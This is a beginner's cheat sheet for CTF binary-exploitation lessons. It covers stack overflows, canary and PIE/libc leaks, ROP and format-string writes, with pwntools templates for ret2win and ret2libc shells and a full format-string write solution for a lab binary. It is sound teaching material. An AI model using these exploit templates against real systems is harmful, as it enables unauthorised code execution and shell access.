# PWN CTF NOTES — Beginner Cheat Sheet

Practical reference for the local Pwn lessons: stack overflows, PIE/ASLR, canaries, GOT/PLT, libc leaks, ROP, and format strings.

> **Golden rule:** `leaked address - known offset = base address`. Addresses, offsets, and argument positions differ between binaries. Verify them; don't copy them blindly.

## 1. Must-remember calculations

### PIE base

```text
PIE base = leaked function address - function offset
function runtime address = PIE base + function offset
```

```python
elf.address = leaked_main - elf.sym.main
win = elf.sym.win  # Automatically relocated after setting elf.address
```

### libc base

```text
libc base = leaked libc function address - libc function offset
```

```python
libc.address = leaked_puts - libc.sym.puts
system = libc.sym.system
binsh = next(libc.search(b"/bin/sh\x00"))
```

- The binary and libc normally have **different base addresses**.
- With ASLR enabled, use leaks from the **same running process** that you exploit.
- `elf.sym.main` and `libc.sym.puts` are symbol offsets until their ELF object's `.address` has been set.

---

## 2. Stack basics

- **RIP** — Instruction pointer: current execution address.
- **RSP** — Stack pointer: current top of the stack.
- **RBP** — Frame pointer in functions that use a conventional stack frame.
- **`[rbp]`** — Saved old RBP in that conventional frame.
- **`[rbp+8]`** — Saved return address in that conventional frame.
- **`ret`** — Pops an address from the stack into RIP.
- **`pop rdi`** — Pops 8 bytes from the stack into RDI.

Typical canary-protected stack frame (actual offsets may differ):

```text
Lower memory addresses
┌────────────────────────┐
│ Buffer / local data    │  <- input fills this
├────────────────────────┤
│ Alignment / padding    │  <- if any
├────────────────────────┤
│ Canary (8 bytes)       │  <- must preserve its original value
├────────────────────────┤
│ Saved RBP (8 bytes)    │
├────────────────────────┤
│ Saved RIP (8 bytes)    │  <- overwrite with chosen return address
└────────────────────────┘
Higher memory addresses
```

**Important:** Buffer-to-canary offset and buffer-to-RIP offset are different. Derive them from the actual binary using GDB, disassembly, or controlled tests.

---

## 3. Buffer overflow / ret2win

Minimal ret2win pattern when the saved RIP offset is confirmed to be 40 bytes:

```python
payload = b"A" * 40
payload += p64(elf.sym.win)
```

With a stack canary, preserve the original canary value:

```python
payload = b"A" * offset_to_canary
payload += p64(canary)
payload += b"B" * 8        # Saved RBP, *if* it immediately follows canary
payload += p64(elf.sym.win)
```

A corrupted canary normally triggers `*** stack smashing detected ***` instead of letting the function return. Canary bypass requires the right canary **and** a correctly laid-out payload.

---

## 4. Format-string canary leaks

Sometimes `printf(input)` allows a leak such as:

```text
%15$p
%16$p
%17$p
```

There is **no universal canary position**. Find and verify the index for the actual binary. A typical Linux x86-64 stack canary is 8 bytes and has a zero least-significant byte, but that pattern alone does not prove the value is the canary.

Typical flow:

```text
1. Leak canary using a format string.
2. Leak PIE or libc addresses if needed.
3. Calculate the bases and target addresses.
4. Overflow the buffer.
5. Write the exact canary back at its original location.
6. Overwrite saved RIP and execute win() or ROP.
```

---

## 5. GOT, PLT, and libc

- **PLT:** Executable trampoline/code used to call a dynamically linked function.
- **GOT:** Table of memory slots used by dynamic linking, often containing resolved function addresses.
- **libc:** Shared library implementing functions such as `puts`, `printf`, and `system`.

```python
elf.plt["puts"]  # Address of code used to call puts()
elf.got["puts"]  # Address of the GOT slot for puts()
```

The **address of the GOT slot** is not the same as the **libc function address stored in that slot**.

If an arbitrary-read primitive returns the 8 bytes inside a resolved `puts@got`:

```python
leaked_puts = u64(p.recvn(8))
libc.address = leaked_puts - libc.sym.puts
```

Note: The GOT entry must be resolved to the real function for this libc-base calculation to work; lazy linking may not yet have resolved it.

---

## 6. ROP gadgets

### Linux x86-64 function-call arguments

| Argument | Register |
|---|---|
| 1st | RDI |
| 2nd | RSI |
| 3rd | RDX |
| 4th | RCX |
| 5th | R8 |
| 6th | R9 |

*These registers apply to normal System V AMD64 function calls; Linux syscalls have some different conventions.*

```asm
pop rdi; ret    ; Put next stack value in first argument register
pop rsi; ret    ; Put next stack value in second argument register
pop rdx; ret    ; Put next stack value in third argument register
ret             ; Advance stack by 8 bytes; may fix alignment
```

### Find gadgets with Pwntools

```python
from pwn import *

elf = context.binary = ELF("./chall", checksec=False)
rop = ROP(elf)

pop_rdi = rop.find_gadget(["pop rdi", "ret"])
ret = rop.find_gadget(["ret"])

# Use .address only after checking that a gadget was found.
if pop_rdi is not None:
    pop_rdi = pop_rdi.address
if ret is not None:
    ret = ret.address
```

For PIE, set `elf.address` to the leaked runtime base before using gadget addresses in the payload.

If your binary lacks a gadget, search libc instead:

```python
libc = ELF("/path/to/libc.so.6", checksec=False)
libc.address = leaked_puts - libc.sym.puts
pop_rdi = ROP(libc).find_gadget(["pop rdi", "ret"]).address
```

### Gadget-finding commands

```bash
ROPgadget --binary ./chall
ROPgadget --binary ./chall | grep 'pop rdi'
ropper --file ./chall --search 'pop rdi; ret'
```

### Basic ret2libc chain

```python
payload = b"A" * offset_to_rip
payload += p64(ret)        # Optional alignment gadget when needed
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(system)
```

```text
ret (alignment, if needed)
  ↓
pop rdi; ret
  ↓
RDI = address of "/bin/sh"
  ↓
system()
  ↓
system("/bin/sh")
```

A standalone alignment `ret` isn't always necessary; diagnose stack alignment based on the actual chain.

---

## 7. Format-string fundamentals

```c
printf("%s", input); // Safe pattern: input treated as data
printf(input);       // Vulnerable: input treated as format instructions
```

| Specifier | Meaning |
|---|---|
| `%p` | Print a pointer value |
| `%x` | Print an unsigned integer in hexadecimal |
| `%s` | Treat an argument as a pointer; read a C string there |
| `%n` | Write printed-character count as an `int` (typically 4 bytes) |
| `%hn` | Write count as a `short` (typically 2 bytes) |
| `%hhn` | Write count as a `char` (1 byte) |
| `%lln` | Write count as a `long long` (typically 8 bytes) |

### Positional arguments

```text
%1$p    Print argument 1 as a pointer
%6$p    Print argument 6 as a pointer
%7$s    Read a string using the pointer from argument 7
%8$hhn  Write one byte to the address supplied by argument 8
```

### Find where your input appears

```text
AAAABBBB|%6$p|%7$p|%8$p
```

Look for `0x4242424241414141` (the bytes of `AAAABBBB` interpreted as little-endian). If this appears for `%6$p`, the first 8 bytes of the input can be interpreted as argument 6 **in that specific binary**.

The positional index is **not** a memory address. `printf(input)` with too few arguments is undefined behavior; these discoveries are properties of a particular compiled binary/run.

---

## 8. Format-string writes and printed counts

`%n` writes the **number of characters printed so far by this same `printf` call**.

Example when argument 1 is a valid pointer:

```text
AAAA%1$n      -> writes 4
%2$25c%1$n    -> writes 25 (24 padding spaces + one character)
```

The field width **includes** the character (`25` = 24 spaces + `X`, not 25 spaces + `X`).

### Sizes and count wrapping

| Format | Bytes written | Low bits stored |
|---|---:|---:|
| `%hhn` | 1 | 8 bits (mod 256) |
| `%hn` | 2 | 16 bits (mod 65,536) |
| `%n` | Typically 4 | 32 bits |
| `%lln` | Typically 8 | 64 bits |

For a printed count of 300 (`0x12c`):

```text
%hhn -> 0x2c (44)
%hn  -> 0x012c (300)
%n   -> 0x0000012c (300)
```

Use the write size appropriate for the target. Writing 4 bytes through `%n` to a 1-byte `unsigned char` can corrupt the next 3 bytes.

For a target such as `0x12345678` on little-endian x86-64, the bytes in memory are `78 56 34 12`. It can sometimes be constructed with four `%hhn` writes or two `%hn` writes at adjacent addresses.

---

## 9. Variable size, address, and packing

```c
unsigned char approved = 0;
```

```text
Address of approved = 0x404049   (WHERE it lives)
Size of approved    = 1 byte     (HOW MUCH memory it occupies)
```

The number of hexadecimal digits in an address **does not tell you the variable's size**.

On typical Linux x86-64:

| C type | Typical size |
|---|---:|
| `char` / `unsigned char` | 1 byte |
| `short` | 2 bytes |
| `int` | 4 bytes |
| `long` | 8 bytes |
| `long long` | 8 bytes |

Check with GDB (if debug information is available):

```gdb
p sizeof(approved)
```

Or inspect symbol metadata:

```bash
readelf -sW ./chall | grep ' approved$'
```

### `p64()` / `u64()`

```python
p64(0x404049)
# b'I@@\x00\x00\x00\x00\x00'
# Hex bytes: 49 40 40 00 00 00 00 00
```

- `p64()` packs an **integer address** into 8 bytes (little-endian for amd64).
- `u64()` unpacks 8 bytes back into an integer.
- `%hhn` writes **1 byte at the pointed-to address**.
- An 8-byte address can point to a **1-byte variable**.

---

## 10. Minimal Pwntools script

```python
from pwn import *

elf = context.binary = ELF("./chall", checksec=False)
context.log_level = "error"

p = process(elf.path)

# Receive / parse leaks here.
# Calculate PIE/libc bases here.
# Build payload using verified offsets.

payload = b"A" * offset_to_rip
payload += p64(target_address)

p.sendafter(b"Input:", payload)
p.interactive()
```

### Common helpers

```python
p.recvline()                     # Read one line
p.recvuntil(b"> ")              # Receive through delimiter
p.recvn(8)                       # Receive exactly 8 bytes
p.send(payload)                  # Send bytes
p.sendline(payload)              # Send bytes + newline
p.sendafter(b"> ", payload)      # Wait then send
p.sendlineafter(b"> ", payload)  # Wait then sendline
p.interactive()                  # Interact with a running process
p.recvall()                      # Read until EOF

p64(address)                     # Integer -> 8 bytes
u64(data)                        # 8 bytes -> integer
int(b"0x401156", 16)             # Hex text -> integer
hex(address)                     # Integer -> hex text
```

### PIE + GOT + libc base template

```python
from pwn import *

elf = context.binary = ELF("./chall", checksec=False)
libc = ELF("/path/to/libc.so.6", checksec=False)
p = process(elf.path)

# These must be obtained from actual vulnerabilities in this SAME process:
leaked_main = ...
leaked_puts = ...

elf.address = leaked_main - elf.sym.main
libc.address = leaked_puts - libc.sym.puts

pop_rdi = ROP(libc).find_gadget(["pop rdi", "ret"]).address
system = libc.sym.system
binsh = next(libc.search(b"/bin/sh\x00"))
```

This is a **template, not a universal exploit**. Each challenge has different I/O prompts, leaks, offsets, and binary mitigations.

---

## 11. My `fmt5` arbitrary write lab

```python
from pwn import *

elf = context.binary = ELF("./fmt5", checksec=False)
context.log_level = "error"
p = process(elf.path)

payload = b"%1$65c%8$hhn"
payload = payload.ljust(16, b"\x00")
payload += p64(elf.sym.approved)

p.sendlineafter(b"Enter your input:\n", payload)
print(p.recvall().decode("latin-1"))
```

Explanation:

1. `%1$65c` prints a field **65 characters wide**.
2. `%8$hhn` writes the printed count (`65`) as **one byte** through the pointer at argument 8.
3. `.ljust(16, b"\x00")` puts the next data on the intended 8-byte boundary and terminates the format string.
4. `p64(elf.sym.approved)` supplies the **address** of the 1-byte `approved` variable.
5. `approved` becomes `65`, allowing the program to call `win()`.

The offset, address, and argument position are **specific to `fmt5`**.

---

## 12. Useful terminal and GDB commands

### Terminal

```bash
file ./chall
checksec --file=./chall
nm -n ./chall | grep ' win$'
nm -n ./chall | grep ' main$'
readelf -sW ./chall
objdump -d -M intel ./chall
objdump -R ./chall
ROPgadget --binary ./chall
```

### GDB / Pwndbg

```gdb
set context-sections ''
break main
run
info registers rip rsp rbp rdi
x/8gx $rsp
x/gx $rbp+8
disassemble vulnerable
p/x &win
p sizeof(approved)
```

For a conventional stack-canary frame, `x/gx $rbp-8` **may** display the canary. Verify its actual location from disassembly first.

---

## 13. Quick Pwn challenge workflow

1. Inspect the binary: `file`, `checksec`, `nm`, `objdump`.
2. Identify where input is read: `read`, `gets`, `fgets`, `scanf`, etc.
3. Look for memory bugs: overflow, `printf(input)`, arbitrary read/write.
4. Determine the canary value if there is one and you need to overwrite past it.
5. Find the saved RIP offset or format-string argument position.
6. Determine whether PIE/libc address leaks are needed.
7. Calculate real runtime addresses using `leak - offset = base`.
8. Build the smallest payload that targets the intended behavior.
9. Verify success with the actual flag, `win()` output, or commands executed in the shell.

### Four ideas to memorize first

1. **`leak - offset = base`** (for PIE and libc).
2. **`p64(address)` packs a pointer; the pointed-to variable may have a different size.**
3. **`pop rdi; ret` places a first argument into RDI before returning into a function.**
4. **`%n` writes the number of characters already printed, using a pointer argument.**

*Practice only on binaries and environments you're authorized to test.*
